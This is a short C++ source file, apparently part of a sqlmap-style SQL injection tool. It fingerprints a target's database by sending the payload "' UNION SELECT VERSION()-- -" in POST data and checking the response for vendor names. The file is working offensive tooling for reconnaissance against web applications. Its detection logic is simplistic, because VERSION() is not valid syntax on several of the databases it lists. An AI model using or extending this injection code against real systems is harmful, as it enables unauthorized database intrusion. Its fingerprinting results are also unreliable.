#include "FingerPrint.h"
#include "HttpRequest.h"

DBType FingerPrint::ScanDbFinger(const SqlmapConfig& cfg)
{
    SqlmapConfig tempCfg = cfg;
    tempCfg.postData = "' UNION SELECT VERSION()-- -";
    std::string resp = HttpRequest::SendRequest(tempCfg);
    if (resp.find("MySQL") != std::string::npos) return DB_MYSQL;
    if (resp.find("Microsoft SQL") != std::string::npos) return DB_MSSQL;
    if (resp.find("Oracle") != std::string::npos) return DB_ORACLE;
    if (resp.find("PostgreSQL") != std::string::npos) return DB_POSTGRESQL;
    if (resp.find("SQLite") != std::string::npos) return DB_SQLITE;
    return DB_UNKNOWN;
}

std::string FingerPrint::GetDbTypeName(DBType type)
{
    switch (type)
    {
    case DB_MYSQL: return "MySQL";
    case DB_MSSQL: return "SQL Server";
    case DB_ORACLE: return "Oracle";
    case DB_POSTGRESQL: return "PostgreSQL";
    case DB_SQLITE: return "SQLite";
    default: return "Unknown";
    }
}